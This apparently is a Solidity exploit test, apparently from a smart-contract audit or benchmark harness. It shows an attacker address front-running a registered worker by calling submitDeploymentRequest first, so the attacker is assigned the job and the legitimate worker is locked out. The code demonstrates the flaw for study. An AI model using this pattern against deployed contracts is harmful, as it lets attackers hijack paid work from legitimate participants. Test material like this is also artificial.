// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L08_r1 is ExhibitHarness {
    address internal constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER = address(0xB0B);

    function _createRequest(bytes32 pid, string memory proposal, string memory url)
        internal
        returns (bytes32 requestID)
    {
        vm.prank(USER);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("front_run", 1);

        // Legitimate worker registers.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");
        bytes32 reqA = _createRequest(pidA, "proposalA", "serverA");
        bytes32 reqB = _createRequest(pidB, "proposalB", "serverB");

        // Baseline: legitimate worker can claim a normal request.
        vm.prank(WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "worker could not claim before attack");

        // Attacker front-runs the legitimate worker and claims request B.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        (BlueprintCore.Status status, address assignedWorker) =
            blueprint.requestDeploymentStatus(reqB);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "attacker did not claim");
        assertEq(assignedWorker, ATTACKER, "attacker not assigned");

        // Legitimate worker is now blocked from claiming request B.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "operation still works");
    }
}
